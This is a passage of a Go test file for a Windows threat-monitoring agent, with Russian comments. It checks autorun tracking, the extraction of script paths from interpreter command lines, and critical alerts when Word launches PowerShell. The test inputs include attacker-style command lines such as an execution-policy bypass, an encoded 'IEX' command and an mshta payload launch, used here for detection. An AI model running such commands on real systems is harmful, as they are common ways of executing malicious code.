	tm.update(&threatRaw{At: t2, NumCPU: 4, NetOK: true}, 0, t2)
	if len(tm.st.Autoruns) != 2 {
		t.Fatalf("сбой скрипта не должен чистить базу: %+v", tm.st.Autoruns)
	}
	if n := len(persist()); n != 1 {
		t.Fatalf("сбой скрипта: %d находок", n)
	}
	// запись удалена — новой тревоги нет, база схлопывается
	t3 := t2.Add(7 * time.Second)
	raw3 := &threatRaw{At: t3, NumCPU: 4, NetOK: true, AutorunsOK: true,
		Autoruns: map[string]string{"LM:Updater": "C:/Update/u.exe"}}
	tm.update(raw3, 0, t3)
	if len(tm.st.Autoruns) != 1 {
		t.Fatalf("база после удаления: %+v", tm.st.Autoruns)
	}
	if n := len(persist()); n != 1 {
		t.Fatalf("удаление: %d находок", n)
	}
}

// 1.0.128: из командной строки — путь исполняемого скрипта (и только его:
// чтение, копирование и -Command не считаются запуском).
func TestScriptExecPath(t *testing.T) {
	ps := `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
	cases := []struct {
		proc, cmd, want string
	}{
		{ps, `powershell -NoProfile -File "C:\Job\run.ps1"`, `C:\Job\run.ps1`},
		{ps, `powershell -ep bypass C:\Job\run.ps1`, `C:\Job\run.ps1`},
		{ps, `powershell -Command "Get-Content C:\Job\run.ps1"`, ""},
		{ps, `powershell -enc SQBFAFgA`, ""},
		{`C:\Windows\System32\wscript.exe`, `wscript.exe //B "C:\Job\run.vbs"`, `C:\Job\run.vbs`},
		{`C:\Windows\System32\cscript.exe`, `cscript C:\Job\run.js`, `C:\Job\run.js`},
		{`C:\Windows\System32\cmd.exe`, `cmd /c "C:\Job\up.bat"`, `C:\Job\up.bat`},
		{`C:\Windows\System32\cmd.exe`, `cmd /c backup.bat`, `backup.bat`},
		{`C:\Windows\System32\cmd.exe`, `cmd /c copy C:\a.ps1 C:\b.ps1`, ""},
		{`C:\Windows\System32\cmd.exe`, `cmd /c type notes.txt`, ""},
		{`C:\Windows\System32\cmd.exe`, `cmd /c robocopy C:\Scripts D:\Backup`, ""},
		{`C:\Windows\System32\mshta.exe`, `mshta C:\Job\payload.hta`, `C:\Job\payload.hta`},
		{`C:\Windows\System32\where.exe`, `where C:\Job\run.ps1`, ""}, // не интерпретатор и не абсолютный путь-запуск — нет
		{ps, `powershell Get-Process`, ""},
	}
	for _, c := range cases {
		if got := scriptExecPath(c.proc, c.cmd); got != c.want {
			t.Errorf("scriptExecPath(%q, %q) = %q, want %q", c.proc, c.cmd, got, c.want)
		}
	}
}

// 1.0.128: находка kind=script — путь, хеш содержимого, дедуп и смена хеша.
func TestScriptFinding(t *testing.T) {
	tm := newThreatMonitor("")
	tm.selfPID, tm.sysRoot, tm.selfExe = 1, `C:\Windows`, `c:\program files\netmonitor agent\netmonitoragent.exe`
	t0 := time.Date(2026, 11, 29, 10, 0, 0, 0, time.UTC)
	tm.st.Started = t0.Add(-48 * time.Hour)
	dir := t.TempDir()
	sp := filepath.Join(dir, "job.ps1")
	if err := os.WriteFile(sp, []byte("Write-Host 1"), 0o644); err != nil {
		t.Fatal(err)
	}
	wantHash := fmt.Sprintf("%x", sha256.Sum256([]byte("Write-Host 1")))
	ps := `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
	scripts := func() []report.ThreatFinding {
		var out []report.ThreatFinding
		for _, f := range tm.events {
			if f.Kind == "script" {
				out = append(out, f)
			}
		}
		return out
	}
	run := func(at time.Time, cmd string) {
		raw := &threatRaw{At: at, NumCPU: 4, NetOK: true}
		raw.Cmds = []rawCmd{{Time: at, PID: 700, PPID: 400, Parent: `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`, Proc: ps, Cmd: cmd, Src: "4688"}}
		tm.update(raw, 0, at)
	}
	// запуск из документа → critical, с хешем содержимого
	run(t0, `powershell -File "`+sp+`"`)
	got := scripts()
	if len(got) != 1 {
		t.Fatalf("want 1 finding, got %d", len(got))
	}
	f := got[0]
	if f.Sev != "critical" || f.Script != sp || f.Hash != wantHash || !strings.Contains(f.Parent, "winword") {
		t.Fatalf("finding: %+v", f)
	}
	// тот же скрипт ещё раз → та же находка (ключ по пути и содержимому)
	run(t0.Add(7*time.Second), `powershell -File "`+sp+`"`)
	if n := len(scripts()); n != 1 {
		t.Fatalf("dedup: %d findings", n)
	}
	// содержимое изменилось → новая находка, несмотря на тот же путь
	if err := os.WriteFile(sp, []byte("Write-Host 2"), 0o644); err != nil {
		t.Fatal(err)
	}
	run(t0.Add(14*time.Second), `powershell -File "`+sp+`"`)
	got = scripts()
	if len(got) != 2 {
		t.Fatalf("changed content must be a new finding: %d", len(got))
	}
	// файлоперация и -Command — не запуск
	run(t0.Add(21*time.Second), `cmd /c copy "`+sp+`" C:\b.ps1`)
	run(t0.Add(28*time.Second), `powershell -Command "Get-Content `+sp+`"`)
	if n := len(scripts()); n != 2 {
		t.Fatalf("file ops must not alert: %d findings", n)
	}
}
